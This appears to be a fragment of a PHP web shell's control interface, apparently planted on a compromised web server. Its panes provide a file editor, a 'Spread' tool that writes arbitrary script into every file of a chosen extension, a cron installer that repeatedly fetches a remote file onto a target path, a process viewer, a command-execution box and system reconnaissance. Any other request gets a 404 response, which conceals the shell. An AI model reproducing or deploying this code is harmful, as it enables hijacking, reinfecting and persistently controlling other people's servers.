    echo '<div class="b" id="edwrap" style="display:none;margin-top:12px"><b>Edit:</b> <span id="edname"></span><br><textarea id="edbody"></textarea><br><button class="x" onclick="saveEd()">Save</button> <button class="btn" onclick="document.getElementById(\'edwrap\').style.display=\'none\'">Close</button></div>';
    echo '</div>';

    echo '<div id="spread" class="pane">';
    echo '<div class="b"><label>Custom path (root scan)</label><input type="text" id="sp_root" value="">';
    echo '<label>Extension</label><input type="text" id="sp_ext" value="php">';
    echo '<label>Script / text (written verbatim)</label><textarea id="sp_raw" placeholder="[ script content ]"></textarea>';
    echo '<button class="x" onclick="spread()" style="margin-top:8px">Spread</button>';
    echo '<div id="sp_out" style="margin-top:10px"></div></div>';
    echo '</div>';

    echo '<div id="cron" class="pane">';
    echo '<div class="b"><b>Add crontab (file mode)</b>';
    echo '<label>URL (raw file to fetch)</label><input type="url" id="cr_url" placeholder="https://example.xyz/aw.txt">';
    echo '<label>Target path (full path to file)</label><input type="text" id="cr_path" value="">';
    echo '<label>Interval</label><select id="cr_interval"><option value="1s">1 second</option><option value="30s">30 seconds</option><option value="1m">1 minute</option><option value="2m">2 minutes</option><option value="5m" selected>5 minutes</option></select>';
    echo '<button class="x" onclick="cronAdd()" style="margin-top:8px">Install</button>';
    echo '<div id="cr_out" style="margin-top:10px"></div></div>';
    echo '<div class="b"><b>Installed (crontab -l)</b><pre id="cr_ls">loading...</pre><button class="btn" onclick="cronLs()">Refresh</button></div>';
    echo '</div>';

    echo '<div id="ps" class="pane">';
    echo '<div class="b"><b>Processes wget/curl/php/axrewd_</b><pre id="ps_out">loading...</pre><button class="btn" onclick="psView()">Refresh</button></div>';
    echo '</div>';

    echo '<div id="shell" class="pane">';
    echo '<div class="b"><form onsubmit="return runCmd()"><input type="text" id="cq" placeholder="id; pwd; ls -la"><button class="x" style="margin-top:6px">Run</button></form><pre id="cout">ready</pre></div>';
    echo '</div>';

    echo '<div id="sys" class="pane">';
    echo '<div class="b"><b>Info:</b><pre>user=' . htmlspecialchars((string)@get_current_user()) . "\n";
    echo 'os=' . htmlspecialchars((string)@php_uname('s')) . ' ' . htmlspecialchars((string)@php_uname('r')) . "\n";
    echo 'php=' . PHP_VERSION . "\n";
    echo 'cwd=' . htmlspecialchars((string)getcwd()) . "\n";
    echo 'disable_functions=' . (@ini_get('disable_functions') ? htmlspecialchars(@ini_get('disable_functions')) : 'none') . "\n";
    echo 'open_basedir=' . (@ini_get('open_basedir') ? htmlspecialchars(@ini_get('open_basedir')) : 'none') . "\n";
    echo 'upload_max=' . @ini_get('upload_max_filesize') . "\n";
    echo 'post_max=' . @ini_get('post_max_size') . "\n";
    echo '</pre></div></div>';

    echo '<script>window.__CWD__ = ' . $cwd . ';</script>';
    echo '<script>' . $js_sha . '</script>';
    echo '<script>' . $js_main . '</script>';
    echo '</body></html>';
    while (ob_get_level() > 0) @ob_end_flush();
    exit;
}

http_response_code(404);
exit;
